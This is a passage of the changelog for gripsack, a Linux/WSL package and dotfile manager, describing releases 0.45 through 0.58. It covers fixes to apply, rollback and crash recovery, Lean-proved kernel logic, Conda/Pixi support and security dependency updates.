  [#362](https://github.com/gripsack-dev/gripsack/issues/362), [#382](https://github.com/gripsack-dev/gripsack/issues/382)
- `grip update --check` reports every selected output even when a captured
  source is missing. The failed row makes the survey incomplete (exit 2)
  without hiding healthy siblings or changing the lock.
  [#377](https://github.com/gripsack-dev/gripsack/issues/377)

### Verification

- Recovery now has a storage-level proof for retiring leaf undo records.
  After an interrupted cleanup, a committed run cannot leave a stale undo
  record without its marker; an uncommitted leaf is at its prior or at the
  exact edit recovery preserved. Both guarantees cover process death and
  modeled power loss, not arbitrary external writers or eventual recovery.
  [#367](https://github.com/gripsack-dev/gripsack/issues/367)

## [0.58.0] — Durable journal evidence

### Fixed

- On Linux, a temporary read-only reference to a page of the selected executable
  no longer causes immediate `Resource busy` failures during commands such as
  `grip trust inspect`. Gripsack retries sealing the same file descriptor within
  the original deadline. It still refuses to use an unsealed executable.
  [#388](https://github.com/gripsack-dev/gripsack/issues/388)

### Verification

- Before a journaled leaf mutation, the Lean proof now checks what recovery
  can **read** after process death or modeled power loss: this transaction's
  marker, the matching entry, and any named prior blob. Omitting either
  publication barrier admits a lost-name or lost-bytes counterexample. This
  is not a physical disk test or a guarantee about subsequent cleanup.
  [#365](https://github.com/gripsack-dev/gripsack/issues/365)


## [0.57.0] — Reliable previews and recovery

### Fixed

- `grip adopt` copies the exact filenames it inspected. A name that cannot be
  represented by `repoFile` (non-UTF-8 bytes or a literal backslash) stops
  generation before anything is copied. Unreadable subtrees and metadata
  errors also stop generation instead of silently omitting files. Deliberately
  skipped links and special files are listed even when nothing is adoptable.
  [#333](https://github.com/gripsack-dev/gripsack/issues/333),
  [#332](https://github.com/gripsack-dev/gripsack/issues/332)
- `grip init` publishes complete scaffold files before marking a workspace
  ready. Correcting a file/directory collision and retrying no longer
  requires deleting generated workspace markers. Existing workspaces are
  still refused. The suggested commands select the actual target directory;
  a failed `git init` is distinguished from a missing optional Git.
- `grip update --check` surveys Pixi inputs without retaining the manifest,
  lock or archive in the store. An imported-package survey tells you whether
  you need to import the signed bundle or update its local projection.
- Default rollback names an unreadable predecessor instead of reporting empty
  history. Recovery warnings are labeled even without color, and GC dry runs
  report what *would* be removed or freed. Neither preview nor refusal grants
  additional write authority.
- `grip task status` and `task log` can inspect a retained invocation after
  its checkout is gone. Truncation warnings go to stderr without changing
  the saved bytes on stdout or JSON output. The full-history error links to
  a procedure for archiving terminal receipt/log pairs (see the [wiki](https://github.com/gripsack-dev/gripsack/wiki));
  active and indeterminate task evidence is not pruned.
- SDK preflight diagnoses command bindings without an owning subject,
  incompatible runtime dependencies and package layouts, colliding literal
  destinations, and invalid service and Conda/Pixi/wheel declarations before
  execution. Passive environment artifact references remain data rather than
  native package selections. Shared mutation-lock provenance compares line
  and column numerically. Declaring a schedule alone does not register it;
  applying its profile registers the systemd user timer.

### Changed

- Directory filters take segment prefixes, not globs. Authoring and raw IR10
  reject unsupported glob syntax in both `include` and `exclude`; use `bin`
  for the `bin` subtree, not `bin/*`. Documented artifact placeholders such
  as `{version.bare}` still bind to the producer's lock.
- Diagnostic `runs/` is private (0700), with new JSONL files at 0600.
  Retention keeps the newest 100 completed managed logs, plus active runs
  and the target of `latest`. Pre-0.57 logs and unknown entries are not
  removed. This does not change generation or task history retention.
- Debug and release builds now use the same recovery machine. The expired
  debug-only legacy selector was removed; historical journal records retain
  their meaning. The Deno pin watcher again proposes coupled Linux x86_64
  updates; this release does not change the pinned Deno version.


## [0.56.1] — Safer cleanup after adoption

### Fixed

- [`grip adopt` (#331)](https://github.com/gripsack-dev/gripsack/issues/331)
  distinguishes newly created files from edits to your existing `gripsack.ts`,
  including when a copy fails partway through. To abandon before resuming,
  remove only the listed generated paths. If adopt edited the workspace, it
  names the import and `outputs` entry to remove; otherwise it leaves the
  entrypoint out of the cleanup instructions.


## [0.56.0] — Typed paths and live task output

### Added

- `artifact(output, selector)` now expands release/platform placeholders in
  exec arguments, command env/cwd and environment output values. Each reference
  uses its producing package's lock. Package-subject check `sourcePath` selectors
  use that subject's lock; attached file checks still allow only `sourcePath(".")`.
  This closes the 0.55 gap for checks naming versioned libraries with no commands.
- `grip plan` and JSON `resolved_paths` include typed artifact bindings, with
  the consumer, referenced output, concrete selector and source span, without
  fetching or claiming that the path exists.

### Fixed

- Typed artifact cwd now passes the same canonical containment check as artifact
  arguments and environment values. Unsafe expansions and escaping aliases are
  rejected before a consumer starts.
- `grip task run` flushes stdout chunks immediately, including writes without a
  newline. Dependency steps and postcondition checks get start/completion labels
  on stderr, with pass/fail status and elapsed time. Child stdout and saved log
  bytes remain unchanged; `--json` stays capture-only. Child stderr remains
  bounded per-process capture, printed on completion and separated from labels.

`lit()` values, shell bodies, host/repository paths, names and writable staging
selectors stay literal. Retained hooks/launchers and portable manifest selectors
keep their concrete historical meaning. IR10 and persisted formats are unchanged.
No kernel transition or formal premise changes; the existing Lean gate remains
part of release qualification.

Apply's live progress and separate per-check/hook blocks already shipped in
0.54. Passing blocks are collapsed unless `--verbose`; failures show captured
output. That per-verification capture is intentional, not run-wide buffering.


## [0.55.0] — Release paths follow the lock

### Added

- Package `commands` values and `artifactFile` / `artifactTree` selectors now
  expand the release asset placeholders against the producing package's lock:
  `{version}`, `{version.bare}`, `{os}`, `{arch}`, `{arch.go}`, `{arch.x64}`,
  `{target}` and `{system}`. Bare versioned executables, libraries and selected
  subtrees can follow `grip update` without editing workspace source.
- `grip plan` displays the resolved payload paths before realization, without
  fetching. `grip plan --json` includes them in `resolved_paths`. File existence
  and tree membership still require the frozen artifact.

`{version}` uses the raw locked tag; `{version.bare}` strips one leading lowercase
`v`. Payload selection never retries another version spelling. Missing versions,
unknown tokens and unsafe expanded paths fail with declaration provenance.
Command names, argv/scripts, destinations and repository selectors remain literal.
`archiveRoot: { kind: "single_directory" }` remains the stable wrapper-directory
option. The emitted IR10 shape and persisted formats are unchanged; these path
templates require core 0.55 or later.


## [0.54.0] — The whole apply, proved

### Fixed

- On a case-insensitive filesystem (WSL's `/mnt/c`, macOS by default),
  changing only the case of a destination's spelling no longer deletes it.
  Before, `apply` reported the destination "unchanged" under its new
  spelling and then pruned the old spelling — the same file — leaving
  nothing behind while the new generation recorded it as deployed; rolling
  back across such a change deleted it as well. A re-spelling the
  filesystem resolves to the same object is now the same destination: its
  ownership record follows it, and it is never pruned or released.

- The release-archive example on the packages page ran into `E128` on an
  ordinary glibc Linux host: its target said `abi: "musl"`, and that was
  compared with the host's libc. The ABI is now read from each executable:
  a static binary runs on any Linux x86_64 host, and a dynamically linked
  one must name the host's loader. Leave `abi` out of `targetPlatform`. If
  you keep it, it is checked against the executable, so `abi: "musl"` on a
  glibc-linked binary is refused.

- A Conda environment with `python` refused to run anything, even
  `python --version`, because conda-forge's Tk links `libX11.so.6` and the
  prefix did not contain it. conda-forge expects its platform libraries
  (X11 client libraries, OpenGL/EGL and ALSA: its "CDT" set) to come from
  the host, and so does gripsack now. `grip build` and `grip apply` print
  which ones a prefix uses (`tools: uses host libX11.so.6 …`). Add
  `strict: true` to `conda.environment({...})` to refuse such a prefix
  instead; switching it needs no new `grip update`.

- Every complete workspace in the website docs and the READMEs is now an
  `examples/workspaces/*` directory, and the e2e gate evaluates, approves,
  updates and applies each one on a stock glibc image. Conda, Pixi and
  Docker examples need the network or an Engine, so the gate only
  evaluates, checks and plans those.

- A post-activation hook no longer runs after the selected generation
  changed under it. Before, `current` was checked once before the first
  hook, so if a hook (or anything else) re-pointed `current`, the remaining
  hooks still ran for a generation that was no longer selected. Now every
  hook launch re-checks it: the remaining hooks stop, `apply` warns
  "activation evidence retained", and the next run marks them superseded —
  they never run.

### Changed

- `grip apply` shows progress while it works instead of printing
  everything at the end. Phases and the unit in progress ("ripgrep …
  acquiring github-release …", "personal … running hook verify-rg") appear
  on stderr: as a spinner on a terminal, or one plain line each when
  piped. Report lines and the final `applied —` line still go to stdout,
  each printed as soon as its step finishes.

- Checks and hooks that run during `apply` print one block each: a header
  (`personal ▸ hook verify-rg $ rg --version`), then the tool's output
  under a `│` (stdout) or `┆` (stderr) gutter, then a status line with
  pass/fail and duration. A passing block shows only its first output line
  and a line count; `grip apply --verbose` shows all of it. A failing block
  always shows all of it, marked `✗ FAILED` with the exit status. Tool
  output no longer mixes with gripsack's own lines or with the spinner.
  The run log (`$GRIPSACK_HOME/runs/*.jsonl`) records each block's full
  output.

- Piped `apply` output and `NO_COLOR` runs no longer contain colour codes.
  Before, the final `applied —` line was coloured even when piped.

- `apply` and `rollback` check each destination again immediately before
  writing it, not only when they first journal it. A file another program
  changes while gripsack is recording it is now left alone and the run stops
  ("changed between the drift decision and the mutation — aborting; re-run
  to retry"); before, a change landing while the journal entry was being
  written could be overwritten.
- A destination that has become a directory or a special file is refused by
  name with "gripsack cannot journal it; move it aside to continue".

### Internal

- `grip apply` runs as a machine in the proved kernel: every write,
  release and generation switch is decided there, and the host runs a step
  only when it is exactly what the kernel commanded. Managed blocks,
  garbage collection, the journal run, activation and `grip update`'s lock
  decision are kernel machines too. Directory changes run only when the
  apply or rollback machine commands them. 579 theorems in Lean, up from
  157; the guarantees page lists them.

- Verus is gone. One policy kernel moved into the Lean-proved kernel; the
  rest are plain Rust with tests that catch every mutant Verus used to.
  `gripsack-store`, `gripsack-policy`, `gripsack-fs` and
  `gripsack-process` are folded into `gripsack-host` and their users, and
  a build check rejects dependencies that point outward.


## [0.53.0] — Proved ownership and rollback

### Fixed

- A managed block whose content has carriage returns right before a line
  break (`\r\r\n`, for example) is recognized as gripsack's own again.
  Its recorded sha never matched its content, so every `apply` rewrote the
  block, called it "hand-edited", could switch it to CRLF line ends, and
  activated a new generation for nothing. Such a block is now written once
  and left alone; carriage returns at the end of a content line are dropped.

- `rollback` restores a managed block only from a retained payload that is
  exactly the block the target generation recorded. A block whose retained
  payload no longer matches its record used to be written anyway; rollback
  now names the file and stops before switching ("cannot restore it
  exactly"), leaving the current generation selected.

- gripsack refuses to write a managed block it could not recognize again
  afterwards (for example a comment marker containing spaces) instead of
  appending a new copy of it on every `apply`.

- `rollback` restores exactly what the target generation deployed, or
  refuses before switching. Every file and link is restored to the
  identity that generation recorded (bytes and permission mode, or link
  target), from bytes gripsack retained, and checked against that record
  before anything is written. Older receipts that recorded no mode, or a
  template whose recorded variables no longer reproduce its output, used to
  be restored with a guessed mode or different bytes; rollback now names
  the file and stops ("cannot restore … exactly"). Your own edits are still
  kept, never overwritten.

- A rollback that cannot restore a destination no longer switches anyway.
  A managed block whose file is no longer text (for example, a `~/.bashrc`
  you replaced with binary content) used to be skipped with a warning while
  the generation was still selected as if it had been restored. Rollback
  now refuses, undoes whatever it had already restored, and leaves the
  current generation selected.

- `rollback` never writes into an existing generation. Rolling back to a
  generation from before 0.22 used to write that generation's shell profile
  into it, and to delete the old `$GRIPSACK_HOME/env/profile.sh` outside
  the transaction. Such a generation is now refused with a clear message
  (re-apply that configuration instead); the generation and the old file
  are left as they are.

- `apply` no longer overwrites your replacement of a gripsack-managed
  symlink. If you replaced a link gripsack deployed with your own file or
  link, the next `apply` used to re-point it silently; it now stops, names
  the destination ("changed since gripsack deployed it") and leaves it
  untouched. `plan` shows it as needing `--take-over`, `rollback` keeps it
  and says so, and `apply --take-over` absorbs it (recorded as the prior,
  restored when you undeclare the file).

- A symlink is gripsack's only if gripsack recorded writing exactly that
  link. A link you made yourself that points into gripsack's store
  (`$GRIPSACK_HOME`) used to be treated as gripsack's and re-pointed
  without `--take-over`; it is now refused like any other file that is not
  gripsack's.

- `install.sh` and `grip self-update` work again. They download the release
  tarball and its published `.sha256`, verify it, and install atomically.
  They no longer need the GitHub CLI, Python or a signed release manifest.

- Crash recovery no longer wedges on a destination that became a directory
  (or a FIFO, socket, device, or a symlink with a non-UTF-8 target) after an
  interrupted `apply` or `rollback`. Recovery now refuses by name: the error
  says which destination, what recovery expected there and what it found,
  and how to repair it. Nothing is changed and the journal is kept; move the
  object aside and run the command again. See "Repairing a pending journal"
  in `docs/operations/storage.md`.

- `grip gc` removes the staging directory an `apply` leaves behind when it
  is killed while publishing a generation
  (`generations/.staging-<N>-<pid>`). These were never removed and only
  took disk space. `gc --dry-run` lists them ("removed stale staging …");
  other names under `generations/` are left alone.

### Added

- `grip doctor` shows a pending journal: whether the interrupted run
  committed, what recovery will do with each destination, and — when it
  refuses one — the expected and found state and the fix.

### Changed

- The ownership decision for every copied, templated or linked file (and
  for removing one) is one function in `gripsack-kernel`, proved in Lean:
  gripsack writes, replaces or removes a destination only if nothing is
  there, the live object is exactly what gripsack last wrote, or you gave
  consent (`--take-over`); a file you changed is never written without
  consent; and where a link points never makes it gripsack's. Copies and
  templates behave as before. One deliberate difference: when a
  declaration switches from a symlink to a copy, gripsack now replaces its
  own intact link with the file instead of keeping the link as drift.
  `plan --json` operations gain the authority `drifted`.

- Crash recovery runs as a state machine in `gripsack-kernel`, proved in
  Lean: a restore only replaces the interrupted run's own write (or an
  absence where a prior existed) and re-checks it immediately before
  acting; an object without a journal identity is always refused; the run
  marker is removed only after a barrier that follows every record removal;
  and nothing is restored before the commit classification judged the run
  uncommitted. Behaviour is otherwise unchanged. A destination that changes
  while recovery is restoring it now stops recovery (journal kept) instead
  of being overwritten.

- `grip gc` runs as a state machine in `gripsack-kernel`, proved in Lean:
  nothing is deleted while recovery or activation is pending or in a dry
  run; a generation is pruned only from the oldest excess beyond
  `keep_generations`, never the current one, and never while a kept
  generation still needs it to roll back to; a store or prior entry is
  removed only if no kept generation and no workspace or schedule root
  references it; and payloads go only after the pruned generations are
  durably retired. Before each deletion `gc` now re-checks what it
  inventoried: if `current` changed, or an entry was replaced, it stops
  ("run gc again") instead of deleting.

### Internal

- The `store_gc` fuzz target is gone: what it asserted is now proved.

- The hand-written recovery models (`journal/model.rs`,
  `repeated_model.rs`) are replaced by crash exploration of the shipped
  recover machine over the in-memory storage model (every kill and
  power-loss cut, recovery crashed again, external writes injected). Debug
  builds keep the previous engine behind `GRIPSACK_ENGINE=legacy` for one
  release.


## [0.52.0] — Verified foundation, phase one

A foundation release: no command or workspace authoring changes. It starts
plan 0056, which moves Gripsack's core decisions into a small kernel proved
in Lean.

### Changed

- Commit classification after a crash, garbage-collection admission and
  pruning, and journal record publication now run from `gripsack-kernel`, a
  dependency-free crate whose Rust is translated to Lean (Charon/Aeneas) and
  proved there: 34 theorems, standard axioms only, each calibrated against
  deliberately broken variants. Behaviour is unchanged; the proofs now cover
  the exact code that ships.
- Release assets no longer include the release-evidence JSON, runtime-evidence
  JSON or qualification bundle. The core tarball, Conda helper (with manifest
  and licences), SDK tarball, checksums and `install.sh` are unchanged in form.

### Internal

- Release is now local qualification of the exact source plus one script that
  publishes those same bytes; committed evidence logs, receipt checkers and
  waiver plumbing were removed.


## [0.51.0] — Native workspaces

### Added

- Literal `bash` template blocks with an explicit pinned interpreter, typed
  environment/cwd bindings, strict shell options and source-mapped diagnostics.
  The same body works with `runBash`; JavaScript interpolation is rejected.
- Workspace-owned OCI services through the Docker Engine API: digest-pinned
  images, loopback ports, retained named volumes, explicit health commands and
  dependency ordering. `up`, `down` and service status/log commands manage only
  recorded owned resources. Tasks can require healthy services without starting
  them implicitly. Inherited environment values stay out of retained declarations.
- Captured user schedules on qualified systemd 255 managers. Manual and timed
  tasks share command admission, mutation locks, postconditions and bounded logs.
  Registration participates in profile activation, update, removal and rollback;
  stale revisions cannot begin execution, while an already admitted run may finish.
- Offline semantic snapshots and comparisons, bounded JSON/TOML/byte configuration
  views, structured planning, and private saved deployment plans. Saved apply
  rejects stale bindings; redacted or missing evidence remains explicitly unknown.
- Signed passive native package bundles, complete independently signed dependency
  closures, OCI registry transport, and recipient-authored package/environment
  consumption. Compatibility is checked against declared Linux ABI, kernel and
  CPU requirements; import itself installs no task, schedule or profile.
- Original-archive Conda reconstruction and explicitly hash-pinned binary wheels,
  including supported selected Pixi wheel records. The pinned helper uses the
  maintained UV installer offline; source distributions, editable packages,
  package-owned build scripts and silent dependency resolution are not supported.
  Wheel closure admission accepts deterministic platform-string markers while
  refusing malformed comparisons, unfrozen host facts and incomplete extras.
  Wheel ZIP handling uses patched ZIP 9 in both the core and standalone helper,
  retaining strict filename decoding and archive-bound checks.

### Fixed

- Repeated native dependency admission shares one operation-local authority
  scope, binding current policy, receipts, budgets and retained input snapshots.
  Shared cyclic closures no longer exhaust descriptors; changed evidence
  invalidates reuse instead of inheriting a previous operation's approval.
- Applying unchanged approved sources can re-realize a cold store and publish
  fresh semantic review evidence. Missing historical evidence is never invented;
  incomplete, corrupt, nonprivate or symlinked retained artifacts still refuse.

### Removed

- macOS/Homebrew authoring and the BuildKit source-build/image-production backend,
  worker provisioning, bridge assets and obsolete backend-only verification code.
  Existing Docker images for services and OCI transport for passive bundles are
  separate features, not a replacement source builder.
- Obsolete current-runtime recipe planning and empty realization maps. Historical
  receipts and ownership/rollback/GC readers remain data boundaries, not authoring
  compatibility paths.

### Compatibility and verification

- Current core and SDK use IR10; current lock writers use version 3 and the Conda
  helper uses protocol 4. Retained version-2 locks remain readable; explicit
  `update` migrates their format while preserving unselected pins.
- Routine qualification selects twelve practical gates. Formal/model, mutation,
  fuzz, exhaustive persistence, duplicate GNU, two-build reproducibility and
  disruptive timing campaigns are optional on explicit owner request. An unrun
  check is not a passing claim. Release qualification and public artifact
  verification are recorded separately from these source changes.

## [0.50.0] — One workspace

- **One authoring surface:** `gripsack.ts` describes packages, environments,
  profiles, tasks and images. The core and SDK use the single strict IR9 contract.
- Removed the legacy module DSL, universal step pipeline, old IR readers,
  module-linter integration and Brew/Pixi package fetchers. Coherent Conda
  environments and explicit `pixi.fromLock()` imports remain.
- `grip init` and `grip adopt` create workspace profiles. Existing generations,
  ownership history and rollback data remain usable through ordinary operations.
- Removed retired macOS/Lima execution backends. Linux/WSL x86_64 is the target.
- Optional editor setup downloads the SDK archive matching the installed core;
  it no longer assumes a matching npm publication.
- Directory growth over restorable prior content refuses before changing files;
  malformed IR diagnostics retain their JSON locations.
- `store-verify` audits retained native packages, environments and OCI payloads,
  including standalone build roots. Ambiguous receipt evidence blocks native repair.
- Product-first website and guides for native tools, environments, dotfiles,
  BuildKit source builds, OCI image exports and explicit tasks.

## [0.48.0]

Publication and qualification are recorded with the
[release artifacts](https://github.com/gripsack-dev/gripsack/releases).
This source version alone is not a passing gate or signature.

### Added

- `[capture] exclude` accepts explicit bounded glob patterns
  (`**/__pycache__`, `.ruff_cache/**`; `*` within one path component, `?` one
  character, whole-component `**`) alongside literal subtrees. Matching is
  deterministic and component-aligned; patterns are recorded verbatim, shown
  by `grip trust inspect` and bound to bundle/policy identity exactly like
  literals. Git ignore rules stay unread; required configuration, lock
  authority, entrypoints and admitted SDK roots refuse glob matches instead
  of being omitted. Glob-only match locations are not captured identity:
  creating/removing nested caches beneath existing directories or changing
  their contents/modes keeps approval valid. New ordinary parent directories
  still change identity. Historical inventory encoding and observed literal
  exclusion behavior are unchanged; every stored inventory field remains
  digest-bound.
- `grip trust inspect|add --focus PREFIX` filters the changed-inventory
  display to one repository subtree. The focused listing keeps full
  inventory paths, prints an unhidden summary (count plus a digest of the
  elided changes) and every policy/runtime/native disclosure line, and the
  recorded approval still binds the exact whole bundle and policy digests;
  JSON output adds `focus` and changes nothing else.

### Fixed

- Core and Conda-helper archive/repodata decoding use `zstd 0.14.3` and
  `zstd-safe 8.2.0`, addressing the newly issued RUSTSEC-2026-0391,
  RUSTSEC-2026-0403 and RUSTSEC-2026-0398 advisories and associated Zstd
  unsoundness warnings. The helper uses the current compatible async codec
  backend; bounded dependency overrides preserve its Rattler/Pixi type family.
- Package preparation accepts tracked, confined relative schema-file aliases
  instead of rejecting every source symlink. Escapes, cycles, absolute links,
  directory targets and untracked inputs still refuse; emitted release payloads
  remain regular files.
- Cargo source packages explicitly include the `.gitignore` embedded by
  `grip init`, including when packaging without a Git checkout.

### Compatibility and migration

- Mutable overlays are guidance, not a capability: self-updating tool trees
  use the explicit update-and-snapshot workflow — pinned repository base,
  `trackedCopyTo` deployment, manual re-capture into reviewed source,
  re-apply — and no workspace command snapshots a live destination; the lock
  pins resolutions, never destination content.
- Core/helper/SDK versions are coordinated at0.48.0. The helper was measured
  in two independent native builds at SHA256
  `5dbc60fc4c45906326db88104a8a0c736e32e6d23fbdaa5c19274415c84165d9`.
  Exact-source practical local qualification remains required before0.48 publication.
- The e2e runner uses modest optimization while explicitly retaining debug
  assertions, overflow checks and fault controls. Its executable copy omits
  DWARF. Runtime deadlines and crash/recovery coverage remain unchanged.
- Installed-release checks run before the full debug flow suite, so package
  consumer failures surface earlier. Three `workspace-file` interruption cases
  are explicitly debug-only; their complete crash/recovery assertions remain
  mandatory in the debug gate, not misapplied to the shipped binary.
- Publication packaging runs before long consumer/flow/persistence checks so
  source-package failures surface earlier without removing any required gate.
- SDK documentation no longer invalidates Rust compiler layers; the generated
  frontend's source and metadata still undergo freshness checking.
-0.48 publication uses locally qualified, unsigned assets at the owner's
  request. No Actions signing or registry publication is implied; use the
  manual release instructions rather than weakening verified updater checks.
- The owner-approved0.48 practical profile requires17 runtime, security,
  installed-consumer, reproducibility and packaging gates, including all96
  persistence partitions. TLC/TLAPS/Verus remain separate research and are
  explicitly not qualified by this release (`REL-FORMAL-048-2026-10-27`).

## [0.47.0] — 2026-10-25 — UNVERIFIED reviewer prerelease

Owner-authorized prerelease from `96ce8e4`, not a signed or fully qualified
release. Ten local gates passed; flows reported682 passed/1 hook-fixture
deadline failure. The actual archive and matching SDK passed an isolated
installation smoke. Formal/persistence/core-repro and complete consumer gates
remain incomplete. Checksums are not signatures. Use the explicit manual
instructions in the [release notes](https://github.com/gripsack-dev/gripsack/releases/tag/core-v0.47.0);
the verified installer/updater deliberately retains its refusal of this build.

### Added

- `repoTree(path, { include, exclude })` discovers approved captured files and
  safe internal aliases in the core. Logical destination paths and executability
  survive traversal; added, removed and retargeted inputs need no generated
  manifest or freshness command. Whole-source capture exclusions remain separate.
- `templateFile(variables, resultDigest?)` renders a `repoFile` source directly,
  preserving its executable classification without a duplicated inline body.
- Profiles can declare `launchers: { directory, commands }` for an explicit
  environment. Generated executable launchers work from editor/SSH PATH,
  retain activation and runtime bindings, and re-admit packages on invocation.
- `archiveRoot: { kind: "single_directory" }` selects one unambiguous real
  archive directory for commands and artifact selectors. A locked release may
  advance without editing version-bearing payload paths; existing strings stay
  literal and ambiguous roots refuse.
- Manual tasks support prerequisite graphs, per-invocation deduplication,
  ordered checks, shared mutation locks, bounded execution and retained status/logs.
- Profile file checks distinguish captured source, rendered candidate and
  deployed subjects. Pre-flip failures compensate destination changes; later
  failures retain activation evidence and require explicit recovery.
- Generation-bound `apply`/`plan --migrate-from N` adopts exact current owned
  links, including directory-link to physical-tree transitions. Replacement
  content and runtimes prepare first; journaled recovery and retained predecessor
  state preserve explicit rollback. This does not widen `--take-over`.

### Fixed

- Explicit takeover no longer gives an intact managed file its own deployed
  bytes as a new user prior. Unrelated drift repair preserves original ownership
  provenance for later undeclaration and rollback.
- Identical complete profile state keeps its generation, including retained
  file-check provenance. Required pre-flip verification can still run; known
  failed late intents are not silently retried.
- Conda/Pixi update preflights exact archives for unsupported lifecycle scripts
  before prefix materialization, reporting the package, archive and script.
  Package scripts remain refused; workspace hooks are a separate lifecycle.
- ELF admission distinguishes static PIE from dynamically interpreted payloads
  using interpreter/dependency evidence. Dynamic executables still require their
  declared ABI and retained or explicitly reviewed runtime libraries.

### Compatibility and migration

- Install matching core/helper/SDK0.47.0 for IR8. Historical readers retain
  their closed contracts; old envelopes do not acquire the new declaration fields.
- Use `grip task run NAME`; inspection is `task list`, `task plan NAME`,
  `task status INVOCATION` and `task log INVOCATION`. There is no legacy CLI shim.
- Replace `treeFiles` and repository-owned tree manifests with `repoTree`.
  Use `trackedCopyTo` when tools load physical siblings or filter font files by
  extension; per-file store targets do not promise original names or directory
  layout. The SDK guide includes the migration example and direct font path.
- Review and approve changed captured inputs and refresh the Gripsack lock when
  upgrading the frontend. `pixi.fromLock` imports the external lock unchanged;
  it does not solve or upgrade those packages.
- Directory ownership uses a distinct journal-v3 domain and retained generation
  metadata. Use the current core for rollback; downgrading a newer store remains
  unsupported. Foreign/drifted objects never become implicit deletion authority.
- Existing profile selection (`grip apply claude`) and terminal `grip trust add`
  reduce content-edit ceremony without scoped trust or automatic text approval.
  The guide distinguishes changed-path inspection from a content diff.
- GNU runtime guidance distinguishes library supply from ABI selection. LuaLS
  releases that derive resource paths from their executable pathname require
  an explicit complete tracked-copy tree and deployed-host wrapper; successful
  host execution is not sealed closure proof.
- Scheduling, portable artifact sharing and the remaining handover capabilities
  are not advertised by this release. Local qualification and public promotion
  are distinct; a published release still requires real signature and consumer
  verification.

### Security

- Stage Rustls0.23.46 and ZIP9.0.5 in both the core and Conda helper dependency
  graphs. Existing archive containment, CRC, resource and permission checks
  remain independent; malformed ZIP filenames fail before materialization.
- Advance ctutils0.4.4 in the core and Conda helper dependency graphs for
  RUSTSEC-2026-0385 (non-constant-time mask generation and `u128` comparisons).
- Keep the helper's compatible Rattler/Pixi family with an attributed upstream
  ZIP9 streaming backport. Helper distributions include its BSD license notice.
- Update certificate verification to rustls-webpki0.103.16 and trusted roots to
  webpki-roots1.0.10 for RUSTSEC-2026-0382/0381. Supply patched Rustls through the
  HTTP client's explicit TLS connector instead of its obsolete bundled roots;
  preserve forward proxies, captured custom CAs, redirects and request budgets.

### Development

- Add a non-publishing Linux/WSL x86_64 local qualification profile using the
  existing Rust, GNU, TypeScript, BuildKit, flow, formal, artifact and consumer
  gates, including all96 persistence partitions. Candidate inputs and outputs
  are explicit; signed promotion and public release remain separate.
- Coordinate core, helper and SDK0.47.0 with IR8; published0.46 artifacts remain
  immutable. The signing-only release workflow consumes qualified local bytes,
  rather than recompiling a different hosted candidate.
- Disable automatic duplicate hosted builds and scheduled fuzz execution;
  retain explicitly dispatched diagnostics and metadata-only upstream watching.
  Provision the byte-pinned attestation verifier before signing. Signing runs
  remain separate from local qualification and do not block unrelated development.
- Use canonical Git-only build-context modes matching ordinary checkouts,
  preserving executable bits without private-umask extraction or permission-only
  cache misses. Audit, installed-consumer and BuildKit-client exports use the
  worker's UID; the frozen audit handoff includes advisory and crate-index data.
- Keep CI-only scripts outside Rust compilation layers. Retain every gate and
  the independent clean-build requirements; this is not a measured speedup claim.
- Classify debug-only fault-control flows explicitly. Installed release
  consumers run release-applicable cases; the debug flow gate still executes
  the fault-injection cases without a waiver.
- Keep published embedded-frontend locks in isolated consumer fixtures rather
  than adding a repository SDK pin that changes their declared import identity.
  Validate native build output records and load the Conda consumer independently
  of the identically named CI dispatcher.
- Refresh the byte-pinned TLAPS rolling-release input to revision901ae51 and
  remove the obsolete external Isabelle options/build-tree workaround. The
  exact-version, fresh-induction and attributed-mutant gates remain mandatory.
- Explicitly disable compression for bounded single-file persistence logs.
  Reattachment verifies the actual Docker log policy before accepting the
  container; the full persistence inventory and log limits are unchanged.

## [0.46.0] — 2026-10-09

### Added

- Linux GNU packages can declare `hostRuntime: { libraryDirectories:
  ["/opt/bb/lib64"] }` for reviewed host libraries and absolute ELF search
  paths. The allowance is package-scoped and follows explicit runtime
  dependencies; absent it, sealed execution remains closed. Aliases,
  transitive search paths and loader shadows cannot enlarge the declared
  roots. Host-dependent packages cannot enter portable image closures.
- `conda.environment` accepts `systemRequirements`, for example
  `{ libc: { family: "glibc", version: "2.28" }, linux: "4.18" }`.
  Declared fields replace the corresponding solve-time virtual packages;
  omitted fields retain measured updater facts. The frozen lock records and
  binds that policy. Changing it requires explicit update and renewed source
  review/approval. Archive ABI/CPU requirements and loader admission remain
  separate from the solve baseline.
- Persistent wrappers for host-dependent packages re-admit the retained
  package/receipt graph and host libraries on every invocation through the
  absolute installed core path. They preserve declared environment values,
  unset/empty distinctions, stdin, arguments and exit status without ambient
  loader-variable or projected-PATH fallback. After moving the core, reapply
  from its new location and refresh activation.

### Compatibility and migration

- The frontend now emits strict IR v7. The core retains executing v6,
  file-profile v5, read-only v4 workspace and v3 module readers; v6 does not
  silently admit the new authority fields. Policy-free package identities and
  v1 receipts retain their existing representation. New host-dependent
  packages use v2 package receipts; this is not a journal-format change.
- Conda helper protocol 3 binds declared solve policy in requests and
  responses. Core/helper/SDK release versions must be installed coherently.
  Lock format v2 is unchanged. Downgrading an existing newer store remains
  unsupported; use the current core for rollback.
- A frontend upgrade can require an explicit Gripsack lock refresh even when
  `pixi.toml` and `pixi.lock` are unchanged. Review/approve the upgraded source,
  run `grip update`, then inspect/review/reapprove the generated `gripsack.lock`
  before frozen consumers. Pixi imports retain the same upstream lock and
  exact archives; do not edit fingerprints or regenerate Pixi's solve to
  bypass a captured-frontend refusal.
- The workspace migration guide now spells out a **separately applied legacy
  prune generation** before ownership cutover. `--take-over` does not adopt
  legacy-owned destinations, and the prune temporarily removes those paths.
- Release trees that load physical siblings must use `artifactTree` with
  `trackedCopyTo`; per-file `symlinkTo` does not preserve physical sibling
  layout. Complete examples also show an executable, profile-managed
  personal/service launcher using existing file APIs.
- Conda guidance documents MatchSpec operators, explicit `xorg-libx11` for
  the demonstrated pyright closure, and producer-specific staging guarantees.
  Core-owned archive/Conda/Pixi publication handles cross-filesystem scratch
  directories; a `$TMPDIR` override is not required for those paths. External
  commands and third-party transports retain their own scratch contracts.
- 0.46.0 ships Linux x86_64/WSL first. ARM artifacts are unavailable until
  native qualification; the installer refuses ARM rather than silently
  installing an older release. Linux/WSL remains the product scope; no macOS
  distribution or qualification is promised.

## [0.45.0] — 2026-10-08

### Fixed

- `pixi.fromLock` frozen consumers no longer fail with `E301: declared source
  differs from its lock`. The captured manifest/lock digests are resolution
  evidence, not declaration fields; both inputs are still re-captured and
  compared before any frozen use. A changed manifest or lock document remains
